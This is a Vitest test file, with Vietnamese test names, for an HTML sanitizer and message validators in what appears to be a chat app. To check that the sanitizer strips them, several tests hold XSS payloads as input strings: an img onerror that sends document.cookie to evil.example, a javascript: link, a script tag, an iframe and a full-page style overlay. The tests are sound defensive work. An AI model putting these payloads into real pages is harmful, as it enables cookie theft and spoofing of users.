import { describe, expect, it } from 'vitest';
import {
  extractPlainText,
  isByteSizeExceeded,
  isMessageEmpty,
  normalizeOutgoingHtml,
  sanitizeRichHtml,
} from '../sanitize';

describe('sanitizeRichHtml', () => {
  it('giữ nguyên định dạng hợp lệ và gắn target/rel an toàn cho link https', () => {
    const input =
      '<p>Xem <a href="https://developer.mozilla.org">tài liệu MDN</a> và <strong>đọc trước</strong>.</p>';
    const out = sanitizeRichHtml(input);
    expect(out).toContain('<strong>đọc trước</strong>');
    expect(out).toContain('href="https://developer.mozilla.org"');
    expect(out).toContain('target="_blank"');
    expect(out).toContain('rel="noopener noreferrer"');
  });

  it('loại bỏ img và thuộc tính onerror', () => {
    const input =
      '<p>Ảnh đẹp <img src="x" onerror="fetch(\'https://evil.example/?c=\'+document.cookie)"></p>';
    const out = sanitizeRichHtml(input);
    expect(out).not.toContain('<img');
    expect(out).not.toContain('onerror');
    expect(out).toBe('<p>Ảnh đẹp </p>');
  });

  it('loại bỏ URL javascript: trong thẻ a', () => {
    const input =
      '<p><a href="javascript:fetch(\'https://evil.example\')">Bấm nhận quà</a></p>';
    const out = sanitizeRichHtml(input);
    expect(out).not.toContain('javascript:');
    expect(out).not.toContain('href=');
    expect(out).toContain('Bấm nhận quà');
  });

  it('loại bỏ thẻ script', () => {
    const input = '<p>Chào cả lớp</p><script>alert(1)</script>';
    const out = sanitizeRichHtml(input);
    expect(out).not.toContain('<script');
    expect(out).toBe('<p>Chào cả lớp</p>');
  });

  it('loại bỏ style inline và thẻ iframe', () => {
    const input =
      '<p style="position:fixed;inset:0;background:#fff">Giả mạo</p><iframe src="https://evil.example"></iframe>';
    const out = sanitizeRichHtml(input);
    expect(out).not.toContain('style=');
    expect(out).not.toContain('<iframe');
    expect(out).toBe('<p>Giả mạo</p>');
  });

  it('cho phép danh sách ul/ol/li và nghiêng em', () => {
    const input = '<ul><li><em>Mục 1</em></li><li>Mục 2</li></ul>';
    expect(sanitizeRichHtml(input)).toBe(input);
  });
});

describe('validate empty & size', () => {
  it('nhận diện <p></p> và khoảng trắng là rỗng', () => {
    expect(extractPlainText('<p></p>')).toBe('');
    expect(extractPlainText('<p>   &nbsp;  </p>')).toBe('');
    expect(isMessageEmpty('<p></p>', false)).toBe(true);
    expect(isMessageEmpty('<p>   </p>', false)).toBe(true);
  });

  it('tin chỉ có ảnh (content rỗng) vẫn hợp lệ', () => {
    expect(isMessageEmpty('<p></p>', true)).toBe(false);
    expect(normalizeOutgoingHtml('<p></p>')).toBe('');
  });

  it('kiểm tra giới hạn 10 KB theo UTF-8 bytes', () => {
    const small = '<p>Hello</p>';
    const large = `<p>${'a'.repeat(11 * 1024)}</p>`;
    expect(isByteSizeExceeded(small)).toBe(false);
    expect(isByteSizeExceeded(large)).toBe(true);
  });
});
